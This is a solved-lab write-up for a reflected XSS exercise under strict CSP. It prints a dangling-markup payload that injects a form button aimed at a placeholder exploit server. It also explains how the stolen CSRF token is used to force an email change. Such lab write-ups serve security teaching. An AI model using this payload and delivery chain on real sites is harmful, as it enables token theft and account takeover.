# Lab 29 — XSS: Reflected XSS protected by very strict CSP, with dangling markup attack

**Level:** Practitioner | **Status:** Solved

## Payload

```
blah@blah"><button formaction="https://EXPLOIT-SERVER" formmethod="get">Click me</button>
```

## Why it worked

CSP: `default-src 'self'; script-src 'self'; ...` — deliberately missing `form-action`. The `email` field on `/my-account` reflects into an input's `value="..."` attribute; breaking out injects a brand-new submit button tied to the *same* form, which already carries the real CSRF token. `formmethod="get"` makes the stolen token travel as a URL query parameter, readable off the exploit server. Because `form-action` governs form submissions and was never restricted by the rest of the policy, CSP never blocks this — it's an ordinary (dangling) form submission.

## Extra context

**Delivery needed two round-trips:** first visit has no CSRF token yet, so the exploit-server script redirects the victim to the crafted `/my-account?email=...` URL containing the injected button; the victim clicks it, submitting the real form (with the real token) as a GET back to the exploit server; the exploit server's own script runs again, this time finds `csrf` in its own URL, and auto-submits a hidden POST straight to `/my-account/change-email` with the stolen token — carried by the victim's own lab-domain session cookie.

---

[← Lab 28](./lab-28.md) · [All XSS labs](./README.md) · [Lab 30 →](./lab-30.md)
